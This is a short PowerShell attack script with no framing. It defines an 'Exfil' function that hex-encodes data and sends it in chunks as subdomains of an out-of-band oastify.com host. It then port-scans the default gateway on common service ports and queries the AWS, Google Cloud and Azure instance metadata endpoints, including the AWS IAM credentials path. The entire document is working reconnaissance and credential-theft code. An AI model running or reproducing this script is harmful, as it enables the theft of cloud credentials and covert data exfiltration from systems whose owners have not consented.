
function Exfil($t, $v) {
  $bytes = [System.Text.Encoding]::UTF8.GetBytes([string]$v)
  $hex = ($bytes | % { $_.ToString("x2") }) -join ""
  for($i=0; $i -lt $hex.Length; $i+=32) {
    $part = $hex.Substring($i, [Math]::Min(32, $hex.Length-$i))
    Invoke-WebRequest -Uri "http://$t-$i-$part.abc123xyz.oastify.com/" -UseBasicParsing | Out-Null
  }
}
$gw = (Get-NetRoute -DestinationPrefix "0.0.0.0/0").NextHop
foreach($p in 80,443,445,3389,5985,8080) {
  $client = New-Object System.Net.Sockets.TcpClient
  $client.Connect($gw, $p)
}
Invoke-WebRequest "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
Invoke-WebRequest "http://metadata.google.internal/computeMetadata/v1/" -Headers @{"Metadata-Flavor"="Google"}
Invoke-WebRequest "http://169.254.169.254/metadata/instance?api-version=2021-02-01" -Headers @{"Metadata"="true"}
